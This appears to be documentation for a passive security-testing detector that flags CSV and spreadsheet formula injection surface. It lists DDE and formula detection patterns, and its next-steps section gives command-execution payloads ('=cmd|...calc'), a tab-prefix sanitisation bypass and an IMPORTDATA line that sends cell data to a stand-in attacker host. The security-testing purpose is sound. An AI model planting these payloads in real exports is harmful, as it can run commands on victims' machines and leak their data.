# CSV / Formula Injection Surface

**ID:** `hunt-csv-formula-injection`
**Category:** Injection (Derived)
**Kind:** Passive
**Colour:** `#f59e0b`

## What it detects

Uses a four-pronged approach to identify CSV and spreadsheet formula injection attack surface.

**Prong A — Response: export Content-Type and filename:** Flags responses with `Content-Type: text/csv`, `application/vnd.ms-excel`, or `application/vnd.openxmlformats-officedocument.spreadsheetml.sheet`. Also detects `Content-Disposition: attachment` headers with `.csv`, `.xls`, or `.xlsx` filenames even when the Content-Type is generic.

**Prong A3 — Response: unescaped formula characters in CSV body:** For `text/csv` responses, scans the body for DDE command patterns (`=cmd|`, `+cmd|`, `=WEBSERVICE(`, `=IMPORTDATA(`, `=HYPERLINK(`, `@SUM(`) and for any cell value starting with `=`, `+`, or `@` followed by alphabetic characters without a leading single-quote escape.

**Prong B1 — Request: export endpoint path/parameter patterns:** Detects requests targeting `/export`, `/download`, `/report`, `/csv`, `/excel`, `/spreadsheet` path segments or query parameters `format=csv/xls/xlsx`, `export=true`, `download=true`, `type=csv/xls/xlsx`.

**Prong B2 — Request: formula injection probe detection:** Detects request parameters containing formula-like values — uppercase function names after injection characters (`=UPPER(`, `+HYPERLINK(`), the tab-bypass pattern `%09=`, and explicit DDE probes (`=cmd|`, `=WEBSERVICE(`).

References `skills/csv-injection/`.

## Detection criteria

**Prong A (response-based):**
- `Content-Type: text/csv` — High confidence (export endpoint)
- `Content-Type: application/vnd.ms-excel` — High confidence
- `Content-Type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet` — High confidence
- `Content-Disposition: attachment; filename=*.csv/xls/xlsx` — High confidence
- `=cmd|`, `+cmd|`, `=WEBSERVICE(`, `=IMPORTDATA(`, `=HYPERLINK(`, `@SUM(` in CSV body — High confidence
- Cell value starting with `=[A-Za-z]` or `+[A-Za-z]` or `@[A-Za-z]` in CSV body — Medium confidence

**Prong B (request-based):**
- Export path or parameter pattern — Low confidence
- Formula probe pattern in parameters (`=UPPER(`, `%09=`, `=cmd|`) — Medium confidence

## Signal output

- **Title:** `DETECT: CSV/Spreadsheet Export Endpoint`, `DETECT: Unescaped DDE/Formula Pattern in CSV Response`, `DETECT: CSV Export Endpoint Pattern in Request`, `DETECT: Formula Injection Probe in Request`
- **Reporter:** `openhunt-detect`
- **Dedup:** `detect:hunt-csv-formula-injection:<host>:<path>:<slug>` — separate finding per detection type (csvct, xlsxct, xlsdisp, ddebody, formulachar, exportpath, reqprobe)

## False positive rate

**Prong A (Content-Type): Very low** — a `text/csv` or spreadsheet Content-Type is unambiguous. The DDE pattern check (`=cmd|`) is virtually zero false-positive rate.

**Prong A3 (formula chars in body): Low–Medium** — the unescaped formula character check (`=[A-Za-z]` at cell start) may occasionally match CSV data that coincidentally starts with an equals-prefixed string that is not a formula. Reviewing the raw cell values clarifies this quickly.

**Prong B (request patterns): Low** — export path and parameter names are specific. Formula probe patterns in requests are meaningful signals whether from legitimate user input or manual testing.

## Next steps

- **Confirmed export endpoint:** Supply `=cmd|"/C calc"|z` as input to every user-controlled field (name, address, notes, etc.), trigger the export, and open in Microsoft Excel or LibreOffice Calc with macros enabled.
- **DDE pattern in body:** The exported file already contains a dangerous formula — report the formula injection vulnerability directly.
- **Tab-bypass probe:** If the server strips leading `=`, test `%09=cmd|"/C calc"|z` (tab prefix) or `+cmd|"/C calc"|z` to bypass naive prefix-strip sanitisation.
- **Google Sheets targets:** Use `=IMPORTDATA("https://attacker.com/?x="&A1)` for SSRF/data exfiltration.
- **Sanitisation bypass:** If single-quote escaping is applied, check whether it is applied consistently — multi-value fields (comma-separated), nested quotes, and CRLF injection in field values are common bypass vectors.

## Community workflow overlap

None — no community Caido workflows cover CSV/formula injection detection.
